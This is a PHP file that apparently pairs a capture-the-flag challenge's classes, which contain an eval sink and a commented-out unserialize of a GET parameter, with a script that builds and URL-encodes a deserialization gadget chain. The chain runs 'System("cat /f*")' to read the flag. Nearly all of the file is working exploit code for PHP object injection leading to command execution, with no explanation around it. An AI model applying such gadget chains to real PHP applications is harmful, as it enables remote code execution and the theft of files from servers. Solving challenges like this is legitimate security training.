<?php 

// include "waf.php";
class NISA{
    public $fun="show_me_flag";
    public $txw4ever;
    public function __wakeup()
    {
        if($this->fun=="show_me_flag"){
            hint();
        }
    }

    function __call($from,$val){
        $this->fun=$val[0];
    }

    public function __toString()
    {
        echo $this->fun;    // *
        return " ";
    }
    public function __invoke()
    {
        checkcheck($this->txw4ever);
        @eval($this->txw4ever);    // * 
    }
}

class TianXiWei{
    public $ext;
    public $x;
    public function __wakeup()
    {
        $this->ext->nisa($this->x);
    }
}

class Ilovetxw{
    public $huang;
    public $su;

    public function __call($fun1,$arg){
        $this->huang->fun=$arg[0];
    }

    public function __toString(){
        $bb = $this->su;
        return $bb();
    }
}

class four{
    public $a="TXW4EVER";
    private $fun='abc';

    public function __set($name, $value)
    {
        $this->$name=$value;
        if ($this->fun = "sixsixsix"){
            strtolower($this->a);
        }
    }
}

// if(isset($_GET['ser'])){
//     @unserialize($_GET['ser']);
// }else{
//     highlight_file(__FILE__);
// }

//func checkcheck($data){
//  if(preg_match(......)){
//      die(something wrong);
//  }
//}

//function hint(){
//    echo ".......";
//    die();
//}

$n = new NISA();
$n -> txw4ever = 'System("cat /f*");';
$n -> fun = "666";

$i = new Ilovetxw();
$i -> su = $n;

$f = new four();
$f -> a = $i;

$i = new Ilovetxw();
$i -> huang = $f;

$t = new TianXiWei();
$t -> ext = $i;

echo urlencode(serialize($t));

?>


